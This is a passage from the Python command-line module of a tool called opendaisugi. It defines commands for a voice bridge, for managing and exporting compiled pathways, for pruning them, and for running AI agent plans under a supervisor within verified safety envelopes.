                f"--listen must be host:port, for example 0.0.0.0:7477. Got {listen!r}.",
                err=True,
            )
            raise typer.Exit(code=1)
        host, port = host_part, int(port_part)
    config = load_config(data_dir / "config.yaml").model_copy(update={"data_dir": data_dir})
    resolved_token_file = (
        token_file if token_file is not None else voice_server.default_token_file(config)
    )
    scheme = "https" if tls_cert is not None else "http"

    def _announce_listening() -> None:
        # Runs only once the socket is actually bound, through serve's own
        # on_bound hook, so a port already in use never prints a line
        # claiming the bridge is listening when it is not.
        typer.echo(f"opendaisugi voice listening on {scheme}://{host}:{port}")

    try:
        voice_server.serve(
            host=host,
            port=port,
            config=config,
            token_file=resolved_token_file,
            tls_cert=tls_cert,
            tls_key=tls_key,
            on_bound=_announce_listening,
        )
    except EngineUnavailable as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=3) from exc
    except UnknownEngine as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=1) from exc
    except FloorNotAvailable as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=3) from exc
    except (OSError, ValueError) as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=1) from exc
    except RuntimeError as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=3) from exc
    except KeyboardInterrupt:
        typer.echo("")


@voice_app.command("ptt")
def voice_ptt_cmd(
    pane: str = typer.Argument(..., help="The pane id to deliver text to."),
    server: str = typer.Option(
        None, "--server", help="The voice server URL. Defaults to voice_server_url in config."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Laptop push-to-talk. Tap space to start recording. Tap it again to stop and send."""
    from urllib.parse import urlsplit

    from opendaisugi.config import load_config
    from opendaisugi.voice.ptt import main_loop

    config = load_config(data_dir / "config.yaml").model_copy(update={"data_dir": data_dir})
    server_url = server or config.voice_server_url
    try:
        parsed = urlsplit(server_url)
    except ValueError as exc:
        typer.echo(
            f"--server must be an http or https URL with a host. Got {server_url!r}.",
            err=True,
        )
        raise typer.Exit(code=1) from exc
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        typer.echo(
            f"--server must be an http or https URL with a host. Got {server_url!r}.",
            err=True,
        )
        raise typer.Exit(code=1)
    main_loop(pane, server_url=server_url, config=config)


@voice_app.command("arm")
def voice_arm_cmd(
    pane: str = typer.Argument(..., help="The pane id to grant direct-send to."),
    for_: str = typer.Option("30m", "--for", help="How long, for example 30m or 2h."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Grant PANE direct send for a time window. Without this, delivered text only previews."""
    import time

    from opendaisugi.config import load_config
    from opendaisugi.voice import deliver as voice_deliver
    from opendaisugi.voice import server as voice_server

    minutes = _validated_arm_minutes(for_)
    config = load_config(data_dir / "config.yaml").model_copy(update={"data_dir": data_dir})
    armed_dir = voice_server.default_armed_dir(config)
    try:
        entry = voice_deliver.arm(pane, minutes=minutes, armed_dir=armed_dir)
    except OSError as exc:
        typer.echo(
            f"Could not write the grant under {armed_dir}. Check the directory, "
            "or pass --data-dir.",
            err=True,
        )
        raise typer.Exit(code=1) from exc
    if json_output:
        typer.echo(json.dumps({"pane": pane, "expires_at": entry.expires_at}))
        return
    until = time.strftime("%H:%M:%S", time.localtime(entry.expires_at))
    typer.echo(f"{pane} armed for {minutes:.0f} minutes, until {until}.")


@voice_app.command("disarm")
def voice_disarm_cmd(
    pane: str = typer.Argument(..., help="The pane id to revoke direct-send from."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Revoke PANE's direct-send grant. Delivered text goes back to preview only."""
    from opendaisugi.config import load_config
    from opendaisugi.voice import deliver as voice_deliver
    from opendaisugi.voice import server as voice_server

    config = load_config(data_dir / "config.yaml").model_copy(update={"data_dir": data_dir})
    armed_dir = voice_server.default_armed_dir(config)
    try:
        removed = voice_deliver.disarm(pane, armed_dir=armed_dir)
    except OSError as exc:
        typer.echo(
            f"Could not remove the grant under {armed_dir}. Check the directory, "
            "or pass --data-dir.",
            err=True,
        )
        raise typer.Exit(code=1) from exc
    if json_output:
        typer.echo(json.dumps({"pane": pane, "removed": removed}))
        return
    if removed:
        typer.echo(f"{pane} disarmed. The grant is gone.")
    else:
        typer.echo(f"{pane} had no grant. Nothing changed.")


@voice_app.command("status")
def voice_status_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show the voice engine, its model, and whether the model is on this box."""
    from opendaisugi.config import load_config
    from opendaisugi.voice import status as voice_status

    try:
        config = load_config(data_dir / "config.yaml").model_copy(update={"data_dir": data_dir})
    except Exception as exc:
        # Refuse as the Go and Rust builds do. The other voice verbs still
        # raise here (ruling VO-R-4).
        typer.echo(
            f"daisugi voice status: {data_dir}/config.yaml does not load: {exc}. "
            "Nothing was changed.",
            err=True,
        )
        raise typer.Exit(code=2) from exc
    st = voice_status.voice_status(config)
    typer.echo(json.dumps(st) if json_output else voice_status.describe(st))


@pathways_app.command("list")
def pathways_list_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """List all compiled pathways."""
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    pathways = store.list_all()
    if json_output:
        typer.echo(
            json.dumps(
                [
                    {
                        "id": p.id,
                        "task_description": p.task_description,
                        "hit_count": p.hit_count,
                        "version": p.version,
                        "distilled_at": p.distilled_at,
                    }
                    for p in pathways
                ]
            )
        )
        return
    if not pathways:
        typer.echo("No compiled pathways.")
        return
    for p in pathways:
        typer.echo(f"{p.id}  hits={p.hit_count}  v{p.version}  {p.task_description}")


@pathways_app.command("show")
def pathways_show_cmd(
    pathway_id: str = typer.Argument(..., help="Pathway id to inspect."),
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show a compiled pathway in detail."""
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    for p in store.list_all():
        if p.id == pathway_id:
            if json_output:
                typer.echo(json.dumps(p.model_dump(mode="json", exclude={"task_embedding"})))
                return
            typer.echo(p.model_dump_json(indent=2))
            return
    typer.echo(f"Pathway {pathway_id!r} not found.", err=True)
    raise typer.Exit(code=1)


@pathways_app.command("stats")
def pathways_stats_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    json_output: bool = typer.Option(False, "--json", help="Emit stats as JSON."),
) -> None:
    """Summarize stored pathways (count, total hits)."""
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    stats = store.stats()
    if json_output:
        typer.echo(json.dumps(stats, indent=2))
        return
    typer.echo(f"count: {stats['count']}")
    typer.echo(f"total_hits: {stats['total_hits']}")


@pathways_app.command("delete")
def pathways_delete_cmd(
    pathway_id: str = typer.Argument(..., help="Pathway id to remove."),
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
) -> None:
    """Delete a compiled pathway."""
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    if store.delete(pathway_id):
        typer.echo(f"Deleted {pathway_id}.")
    else:
        typer.echo(f"Pathway {pathway_id!r} not found.", err=True)
        raise typer.Exit(code=1)


@pathways_app.command("scrub-prompts")
def pathways_scrub_prompts_cmd(
    dry_run: bool = typer.Option(
        False, "--dry-run", help="Count what would change; change nothing."
    ),
    registry: Path | None = typer.Option(
        None, "--registry", help="A pathway registry clone to check first."
    ),
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
) -> None:
    """Take prompt text out of an old journal and pathway store, once.

    A captured trace whose task is a prompt gets its pointer (or the
    placeholder); a pathway row that is not its own public view is deleted;
    both databases are vacuumed. A registry whose git history holds prompt
    text stops the step before anything changes."""
    from opendaisugi.prompt_scrub import RegistryHoldsPrompts, scrub

    try:
        # With no --registry, the clone the registry commands use by default
        # is checked when it is there (security Low).
        if registry is None and (data_dir / "registry").exists():
            registry = data_dir / "registry"
        r = scrub(data_dir, dry_run=dry_run, registry=registry)
    except RegistryHoldsPrompts as exc:
        typer.echo(
            f"stopped, nothing changed: the registry's git history holds prompt text ({exc}). "
            "That history is the owner's to decide on."
        )
        raise typer.Exit(code=3) from None
    if dry_run:
        typer.echo(
            f"would rewrite {r.pointers} trace(s) to a pointer, {r.placeholders} to the placeholder; "
            f"would delete {r.pathways} pathway(s)"
        )
    else:
        typer.echo(
            f"rewrote {r.pointers} trace(s) to a pointer, {r.placeholders} to the placeholder; "
            f"deleted {r.pathways} pathway(s)"
        )


@pathways_app.command("export")
def pathways_export_cmd(
    pathway_id: str = typer.Argument(..., help="Pathway id to export."),
    output: Path = typer.Argument(..., help="Output file path."),
    fmt: str = typer.Option(
        "skill",
        "--format",
        help="Export format: json, skill, mermaid, md, smtlib.",
    ),
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
) -> None:
    """Export a compiled pathway for sharing or inspection."""
    from opendaisugi.pathway_store import PathwayStore
    from opendaisugi.portability import _SUPPORTED_FORMATS
    from opendaisugi.portability import export as _export

    if fmt not in _SUPPORTED_FORMATS:
        typer.echo(
            f"Unknown format {fmt!r}. Supported: {', '.join(_SUPPORTED_FORMATS)}.",
            err=True,
        )
        raise typer.Exit(code=2)

    store = PathwayStore(data_dir / "pathways.db")
    match = next((p for p in store.list_all() if p.id == pathway_id), None)
    if match is None:
        typer.echo(f"Pathway {pathway_id!r} not found.", err=True)
        raise typer.Exit(code=1)
    # An export leaves the box: its public copy, with no prompt text.
    from opendaisugi.pathway_public import NotPublicError, active_public_copy

    try:
        match = active_public_copy(match)
    except NotPublicError as exc:
        typer.echo(f"error: {exc}", err=True)
        raise typer.Exit(code=1) from None

    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_text(_export(match, fmt))  # type: ignore[arg-type]
    typer.echo(f"Exported {pathway_id} → {output} ({fmt})")


@pathways_app.command("import")
def pathways_import_cmd(
    source: Path = typer.Argument(..., help="Path to pathway bundle (.json or .md)."),
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    overwrite: bool = typer.Option(
        False,
        "--overwrite",
        help="Replace an existing pathway with the same ID.",
    ),
    z3_timeout_ms: int = typer.Option(
        500,
        "--z3-timeout-ms",
        min=1,
        max=2**32 - 1,
        help="Z3 timeout for the re-verification, in ms (Z3 takes 1 to 4294967295).",
    ),
) -> None:
    """Import a pathway bundle, re-verify, and admit to the PathwayStore."""
    from opendaisugi.pathway_store import PathwayStore
    from opendaisugi.portability import PathwayImportError, import_pathway

    store = PathwayStore(data_dir / "pathways.db")
    try:
        result = import_pathway(
            source,
            store,
            z3_timeout_ms=z3_timeout_ms,
            allow_overwrite=overwrite,
        )
    except PathwayImportError as e:
        typer.echo(str(e), err=True)
        raise typer.Exit(code=1) from e

    action = "replaced" if result.overwrote_existing else "imported"
    typer.echo(
        f"{action.capitalize()} pathway {result.pathway.id} "
        f"({result.pathway.task_description[:60]})"
    )


@gardener_app.command("prune")
def gardener_prune_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    max_idle_days: float = typer.Option(30.0, "--max-idle-days"),
    max_failure_ratio: float = typer.Option(0.5, "--max-failure-ratio"),
    min_activations: int = typer.Option(5, "--min-activations"),
    dry_run: bool = typer.Option(False, "--dry-run"),
    json_output: bool = typer.Option(False, "--json"),
) -> None:
    """Evict stale / failure-dominated pathways."""
    from opendaisugi.gardener import PruneConfig, prune
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    cfg = PruneConfig(
        max_idle_days=max_idle_days,
        max_failure_ratio=max_failure_ratio,
        min_activations_before_prune=min_activations,
    )
    report = prune(store, cfg, dry_run=dry_run)
    if json_output:
        typer.echo(
            json.dumps(
                {
                    "removed_ids": report.removed_ids,
                    "kept_count": report.kept_count,
                    "reasons": report.reasons,
                    "dry_run": dry_run,
                },
                indent=2,
            )
        )
        return
    verb = "would remove" if dry_run else "removed"
    typer.echo(f"{verb}: {report.removed_count} (kept: {report.kept_count})")
    for pid in report.removed_ids:
        typer.echo(f"  {pid} — {report.reasons.get(pid, '')}")


@gardener_app.command("merge")
def gardener_merge_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    similarity: float = typer.Option(0.92, "--similarity"),
    dry_run: bool = typer.Option(False, "--dry-run"),
    json_output: bool = typer.Option(False, "--json"),
) -> None:
    """Collapse near-duplicate pathways."""
    from opendaisugi.gardener import MergeConfig, merge
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    cfg = MergeConfig(similarity_threshold=similarity)
    report = merge(store, cfg, dry_run=dry_run)
    if json_output:
        typer.echo(
            json.dumps(
                {
                    "merged_pairs": report.merged_pairs,
                    "kept_ids": report.kept_ids,
                    "removed_ids": report.removed_ids,
                    "dry_run": dry_run,
                },
                indent=2,
            )
        )
        return
    verb = "would merge" if dry_run else "merged"
    typer.echo(f"{verb}: {report.merge_count} pair(s)")
    for winner, loser in report.merged_pairs:
        typer.echo(f"  {winner}  <-  {loser}")


@gardener_app.command("run")
def gardener_run_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    dry_run: bool = typer.Option(False, "--dry-run"),
    json_output: bool = typer.Option(False, "--json"),
) -> None:
    """Run the full gardener pipeline (prune + merge)."""
    from opendaisugi.gardener import run_gardener
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    report = run_gardener(store, dry_run=dry_run)
    if json_output:
        typer.echo(
            json.dumps(
                {
                    "prune": {
                        "removed_ids": report.prune.removed_ids,
                        "kept_count": report.prune.kept_count,
                        "reasons": report.prune.reasons,
                    },
                    "merge": {
                        "merged_pairs": report.merge.merged_pairs,
                        "kept_ids": report.merge.kept_ids,
                    },
                    "dry_run": dry_run,
                },
                indent=2,
            )
        )
        return
    verb = "would" if dry_run else ""
    typer.echo(
        f"prune: {verb} removed {report.prune.removed_count}, kept {report.prune.kept_count}"
    )
    typer.echo(f"merge: {verb} merged {report.merge.merge_count} pair(s)")


@gardener_app.command("watch")
def gardener_watch_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    min_interval_s: int = typer.Option(
        3600,
        "--min-interval",
        help="Skip if the last run is newer than this many seconds.",
    ),
    force: bool = typer.Option(False, "--force", help="Ignore the min-interval check."),
    dry_run: bool = typer.Option(False, "--dry-run"),
) -> None:
    """Cron-friendly one-shot gardener. Skips if last run is within --min-interval.

    Designed to be invoked by cron/systemd-timer every few minutes — the
    --min-interval check prevents running more often than desired regardless
    of scheduler granularity. Writes a timestamp file to --data-dir so the
    warden survives restarts.
    """
    import time

    from opendaisugi.gardener import run_gardener
    from opendaisugi.pathway_store import PathwayStore

    stamp_file = data_dir / ".gardener-last-run"
    now = time.time()
    last_run = 0.0
    if stamp_file.exists():
        try:
            last_run = float(stamp_file.read_text().strip())
        except ValueError:
            last_run = 0.0

    elapsed = now - last_run
    if not force and elapsed < min_interval_s:
        payload = {
            "skipped": True,
            "reason": "min_interval_not_elapsed",
            "elapsed_s": round(elapsed, 1),
            "min_interval_s": min_interval_s,
        }
        typer.echo(json.dumps(payload))
        return

    store = PathwayStore(data_dir / "pathways.db")
    report = run_gardener(store, dry_run=dry_run)

    if not dry_run:
        data_dir.mkdir(parents=True, exist_ok=True)
        stamp_file.write_text(f"{now:.3f}")

    typer.echo(
        json.dumps(
            {
                "skipped": False,
                "ran_at": now,
                "dry_run": dry_run,
                "prune": {
                    "removed": report.prune.removed_count,
                    "kept": report.prune.kept_count,
                },
                "merge": {
                    "merged": report.merge.merge_count,
                },
            }
        )
    )


@gardener_app.command("status")
def gardener_status_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    json_output: bool = typer.Option(False, "--json"),
) -> None:
    """Report current store size, pathway activation stats, failure ratios."""
    from opendaisugi.pathway_store import PathwayStore

    store = PathwayStore(data_dir / "pathways.db")
    pathways = store.list_all()
    payload = {
        "count": len(pathways),
        "pathways": [
            {
                "id": p.id,
                "hit_count": p.hit_count,
                "failure_count": p.failure_count,
                "last_activation_at": p.last_activation_at,
            }
            for p in pathways
        ],
    }
    if json_output:
        typer.echo(json.dumps(payload, indent=2))
        return
    typer.echo(f"count: {payload['count']}")
    for p in pathways:
        total = p.hit_count + p.failure_count
        ratio = (p.failure_count / total) if total else 0.0
        typer.echo(f"  {p.id}  hits={p.hit_count}  fails={p.failure_count}  fail_ratio={ratio:.2f}")


def _serialize_session(session) -> dict:
    payload = asdict(session)
    payload["status"] = session.status.value
    payload["verification"] = session.verification.model_dump(mode="json")
    return payload


@app.command("run", hidden=True)
def run_cmd(
    plan_path: Path = typer.Argument(..., exists=True, readable=True, help="Path to plan YAML."),
    envelope_path: Path = typer.Option(
        ..., "--envelope", "-e", exists=True, readable=True, help="Path to envelope YAML."
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR, "--data-dir", help="Root data directory for the journal."
    ),
    dry_run: bool = typer.Option(
        False, "--dry-run", help="Use DryRunExecutor — no real subprocesses."
    ),
    yes: bool = typer.Option(
        False,
        "--yes",
        "-y",
        help="Auto-approve every step (sets DAISUGI_APPROVE=always for this run).",
    ),
    json_output: bool = typer.Option(
        False, "--json", help="Emit the run session as JSON on stdout."
    ),
    agent: str = typer.Option("claude", "--agent", help=_AGENT_HELP),
    tokens: int | None = typer.Option(None, "--tokens", help=_TOKENS_HELP),
    turns: int | None = typer.Option(None, "--turns", help=_TURNS_HELP),
) -> None:
    """Execute PLAN against ENVELOPE under runtime supervision.

    Exit codes: 0 succeeded, 1 failed, 2 verify rejected, 130 aborted.
    """
    from opendaisugi.agent_profiles import configured_table
    from opendaisugi.agentic_executor import AgenticExecutor
    from opendaisugi.supervisor import Supervisor

    _check_agent(agent)
    _check_budget(tokens, turns)

    # plan_path/envelope_path are `typer.Argument(exists=True)`/`typer.Option(exists=True)`,
    # so Typer rejects a missing file before this body runs — only a parse failure
    # on an existing file is reachable here.
    try:
        envelope = Envelope(**yaml.safe_load(envelope_path.read_text()))
    except (yaml.YAMLError, ValueError) as e:
        _fail(
            f"Tried to read the envelope {envelope_path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )
    try:
        plan = ActionPlan(**yaml.safe_load(plan_path.read_text()))
    except (yaml.YAMLError, ValueError) as e:
        _fail(
            f"Tried to read the plan {plan_path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )

    if yes:
        os.environ["DAISUGI_APPROVE"] = "always"

    if dry_run:
        typer.echo("Dry run — no real subprocesses will be spawned")

    if dry_run:
        dry = DryRunExecutor()
        executors = {
            "shell": dry,
            "file_read": dry,
            "file_write": dry,
            "network": dry,
            "agentic": dry,
        }
    else:
        executors = default_executors()
        executors["agentic"] = AgenticExecutor(
            envelope=envelope,
            runtime=agent,
            profiles=configured_table(),
            tokens=tokens,
            turns=turns,
        )
    approval = default_strategy()
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    supervisor = Supervisor(
        executors=executors,
        approval=approval,
        journal=journal,
    )

    try:
        session = asyncio.run(supervisor.run(plan, envelope))
    except KeyboardInterrupt:
        typer.echo("Aborted.", err=True)
        raise typer.Exit(code=130)

    if json_output:
        typer.echo(json.dumps(_serialize_session(session), indent=2, default=str))
    else:
        typer.echo(f"Run {session.id} ({session.status.value})")
        for outcome in session.steps:
            line = (
                f"  {outcome.step_id}: {outcome.status} "
                f"(rc={outcome.rc}, approved_by={outcome.approved_by}, "
                f"{outcome.duration_ms:.1f} ms)"
            )
            typer.echo(line)
            if outcome.error:
                typer.echo(f"      error: {outcome.error}")
            if outcome.stdout:
                for out_line in outcome.stdout.rstrip().splitlines()[:5]:
                    typer.echo(f"      {out_line}")
        if session.trace_id:
            typer.echo(f"Journal: {session.trace_id}")

    if session.status == RunStatus.SUCCEEDED:
        raise typer.Exit(code=0)
    if session.status == RunStatus.REJECTED:
        violations = session.verification.violations
        for v in violations:
            typer.echo(f"  {v.stage}: {v.message}", err=True)
        first = violations[0] if violations else None
        why = f"[{first.stage}] {first.message}" if first else "Verification rejected the plan."
        _fail(
            f"Tried to run the plan {plan_path}.",
            why,
            "Edit the plan or widen the envelope; see the violation above.",
            code=2,
        )
    if session.status == RunStatus.ABORTED:
        raise typer.Exit(code=130)
    raise typer.Exit(code=1)


@app.command("weave", hidden=True)
def weave_cmd(
    plan_path: Path = typer.Argument(..., exists=True, readable=True, help="Path to plan JSON."),
    envelope_path: Path = typer.Option(
        ..., "--envelope", "-e", exists=True, readable=True, help="Path to envelope YAML."
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR, "--data-dir", help="Root data directory for the journal."
    ),
    yes: bool = typer.Option(
        False,
        "--yes",
        "-y",
        help="Auto-approve every step (sets DAISUGI_APPROVE=always for this run).",
    ),
    json_output: bool = typer.Option(
        False, "--json", help="Emit the run session as JSON on stdout."
    ),
    resume: bool = typer.Option(
        False, "--resume", help="Skip steps an earlier run of this plan file finished."
    ),
    rerun: list[str] = typer.Option(
        [], "--rerun", help="On resume, run this started step again (repeatable)."
    ),
    max_parallel: int = typer.Option(
        1, "--max-parallel", help="Run up to this many independent steps of a level at once."
    ),
    agent: str = typer.Option("claude", "--agent", help=_AGENT_HELP),
    tokens: int | None = typer.Option(None, "--tokens", help=_TOKENS_HELP),
    turns: int | None = typer.Option(None, "--turns", help=_TURNS_HELP),
) -> None:
    """Run the plan tree in PLAN against ENVELOPE, with typed slots between steps.

    Exit codes: 0 succeeded, 1 failed, 2 verify rejected, 130 aborted.
    """
    from opendaisugi import weave
    from opendaisugi.agent_profiles import configured_table
    from opendaisugi.agentic_executor import AgenticExecutor
    from opendaisugi.delegating_executor import DelegatingExecutor
    from opendaisugi.journal import Journal
    from opendaisugi.supervisor import Supervisor

    _check_agent(agent)
    _check_budget(tokens, turns)

    try:
        envelope = Envelope(**yaml.safe_load(envelope_path.read_text()))
    except (yaml.YAMLError, ValueError) as e:
        _fail(
            f"Tried to read the envelope {envelope_path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )
    raw = plan_path.read_bytes()
    try:
        obj = json.loads(raw.decode("utf-8"))
        if not isinstance(obj, dict):
            raise ValueError("the plan is not a JSON object")
        plan = ActionPlan(**obj)
    except ValueError as e:
        _fail(
            f"Tried to read the plan {plan_path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )
    try:
        spec = weave.read_slots(obj.get("steps") or [], plan)
    except weave.WeaveError as e:
        _fail(
            f"Tried to weave the plan {plan_path}.", str(e), "Fix the plan and run again.", code=2
        )
    if max_parallel < 1:
        typer.echo("Error: --max-parallel must be 1 or more.", err=True)
        raise typer.Exit(code=2)

    models: dict[str, str] = {}
    for step in plan.steps:
        if step.type == "task":
            if not step.preferred_model:
                step.preferred_model = weave.route_task(step.prompt)
            models[step.id] = step.preferred_model
    if yes:
        os.environ["DAISUGI_APPROVE"] = "always"

    journal = Journal(data_dir=data_dir)
    digest = weave.plan_hash(raw)
    state = weave.state_path(data_dir, digest)
    prior = weave.read_prior(state, journal) if resume else None
    cwd = os.getcwd()
    hook = weave.WeaveHook(
        spec,
        state=state,
        prior=prior,
        rerun=set(rerun),
        plan=plan,
        envelope=envelope,
        data_dir=data_dir,
        digest=digest,
        project=cwd,
    )

    def task_executor(attempt: tuple[int, int] | None) -> DelegatingExecutor:
        return DelegatingExecutor(
            prompt_template=lambda s: weave.task_prompt(s, spec.outputs.get(s.id), attempt),
            json_mode=False,
        )

    executors = default_executors()
    executors["task"] = weave.AttemptsExecutor(task_executor, hook)
    executors["agentic"] = AgenticExecutor(
        envelope=envelope,
        runtime=agent,
        profiles=configured_table(),
        tokens=tokens,
        turns=turns,
    )
    supervisor = Supervisor(
        executors=executors,
        approval=weave.ChoiceAsk(default_strategy(), hook, cwd),
        journal=journal,
        max_parallel=max_parallel,
        hook=hook,
    )
    try:
        session = asyncio.run(supervisor.run(plan, envelope))
    except KeyboardInterrupt:
        typer.echo("Aborted.", err=True)
        raise typer.Exit(code=130)

    if json_output:
        payload = _serialize_session(session)
        payload["weave"] = {
            "plan_hash": digest,
            "state": str(state),
            "models": models,
            "skipped": hook.skipped,
            "filled": hook.filled,
            "slots": hook.slots,
            "choices": hook.choices,
        }
        typer.echo(json.dumps(payload, indent=2, default=str))
    else:
        typer.echo(f"Run {session.id} ({session.status.value})")
        for outcome in session.steps:
            if outcome.status == "skipped":
                typer.echo(
                    f"  {outcome.step_id}: skipped (receipt in {hook.skipped[outcome.step_id]})"
                )
                continue
            typer.echo(
                f"  {outcome.step_id}: {outcome.status} "
                f"(rc={outcome.rc}, approved_by={outcome.approved_by}, "
                f"{outcome.duration_ms:.1f} ms)"
            )
            for fname, (src, slot) in spec.inputs.get(outcome.step_id, {}).items():
                if fname in hook.filled.get(outcome.step_id, {}):
                    typer.echo(f"      filled {fname} from {src}.{slot}")
            ch = hook.choices.get(outcome.step_id)
            if ch is not None and ch["chosen"] is not None:
                card = f"; card {ch['choice_id']}" if ch["choice_id"] else "; no card"
                typer.echo(f"      attempts: chose {ch['chosen']} ({ch['status']}){card}")
            if outcome.error:
                typer.echo(f"      error: {outcome.error}")
            if outcome.stdout:
                for out_line in outcome.stdout.rstrip().splitlines()[:5]:
                    typer.echo(f"      {out_line}")
        if session.trace_id:
            typer.echo(f"Journal: {session.trace_id}")

    if session.status == RunStatus.SUCCEEDED:
        raise typer.Exit(code=0)
    if session.status == RunStatus.REJECTED:
        violations = session.verification.violations
        for v in violations:
            typer.echo(f"  {v.stage}: {v.message}", err=True)
        first = violations[0] if violations else None
        why = f"[{first.stage}] {first.message}" if first else "Verification rejected the plan."
        _fail(
            f"Tried to weave the plan {plan_path}.",
            why,
            "Edit the plan or widen the envelope; see the violation above.",
            code=2,
        )
    if session.status == RunStatus.ABORTED:
        raise typer.Exit(code=130)
    raise typer.Exit(code=1)


_VALID_STAKES = {"low", "medium", "high"}
_VALID_THINKING_BUDGETS = {"light", "standard", "deep"}


@app.command("generate-envelope", hidden=True)
def generate_envelope_cmd(
    task: str = typer.Argument(..., help="Task description to envelope."),
    model: str = typer.Option(
        "anthropic/claude-sonnet-4-20250514",
        "--model",
        help="LLM model, provider/model: anthropic/..., openai/... or ollama/...",
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Root data directory. Unused by this command but accepted for consistency.",
    ),
    json_output: bool = typer.Option(False, "--json", help="Emit JSON instead of YAML."),
    stakes: str = typer.Option(
        "medium",
        "--stakes",
        help="Stakes level: low (uses default), medium (cache), high (always fresh).",
    ),
    low_stakes_envelope: Path | None = typer.Option(
        None,
        "--low-stakes-envelope",
        help="Path to a JSON Envelope file; used when --stakes low is set.",
    ),
    thinking_budget: str = typer.Option(
        "standard",
        "--thinking-budget",
        help="Thinking budget: light, standard, deep (mapped per provider).",
    ),
    llm: str | None = typer.Option(
        None,
        "--llm",
        help="LLM backend: api | claude-code. Default: auto-detect.",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
) -> None:
    """Generate a safety envelope for TASK via an LLM."""
    from opendaisugi.envelope import generate_envelope

    _check_llm_flag(llm)
    if llm is not None:
        os.environ["OPENDAISUGI_LLM_BACKEND"] = llm
    if stakes not in _VALID_STAKES:
        typer.echo(
            f"Invalid --stakes value {stakes!r}. Must be one of: {', '.join(sorted(_VALID_STAKES))}",
            err=True,
        )
        raise typer.Exit(code=2)
    if thinking_budget not in _VALID_THINKING_BUDGETS:
        typer.echo(
            f"Invalid --thinking-budget value {thinking_budget!r}. "
            f"Must be one of: {', '.join(sorted(_VALID_THINKING_BUDGETS))}",
            err=True,
        )
        raise typer.Exit(code=2)
    _echo_resolved(data_dir)

    if stakes == "low" and low_stakes_envelope is not None:
        low_env: Envelope | None = Envelope.model_validate_json(low_stakes_envelope.read_text())
    elif stakes == "low":
        low_env = DEFAULT_LOW_STAKES_ENVELOPE
    else:
        low_env = None

    try:
        envelope = asyncio.run(
            generate_envelope(
                task=task,
                model=model,
                stakes=stakes,
                low_stakes_envelope=low_env,
                thinking_budget=thinking_budget,
            )
        )
    except TaskTooLongError as e:
        typer.echo(str(e), err=True)
        raise typer.Exit(code=2) from e
    except EnvelopeGenerationError as e:
        typer.echo(f"Envelope generation failed: {e}", err=True)
        raise typer.Exit(code=2) from e

    decompose = _resolve_decompose(allow_shell_decomposition, data_dir / "config.yaml")
    if decompose:
        envelope = envelope.model_copy(
            update={
                "permissions": envelope.permissions.model_copy(
                    update={"shell_allow_decomposition": True}
                )
            }
        )
        _warn_if_decomposition_unusable(decompose)
    payload = envelope.model_dump(mode="json")
    if json_output:
        typer.echo(json.dumps(payload, indent=2))
    else:
        typer.echo(yaml.safe_dump(payload, sort_keys=False).rstrip())


@app.command("verify", hidden=True)
def verify_cmd(
    plan_path: Path = typer.Argument(
        ...,
        exists=True,
        dir_okay=False,
        readable=True,
        help="Path to a YAML file containing a serialized ActionPlan.",
    ),
    envelope_path: Path = typer.Option(
        ...,
        "--envelope",
        exists=True,
        dir_okay=False,
        readable=True,
        help="Path to a YAML file containing a serialized Envelope.",
    ),
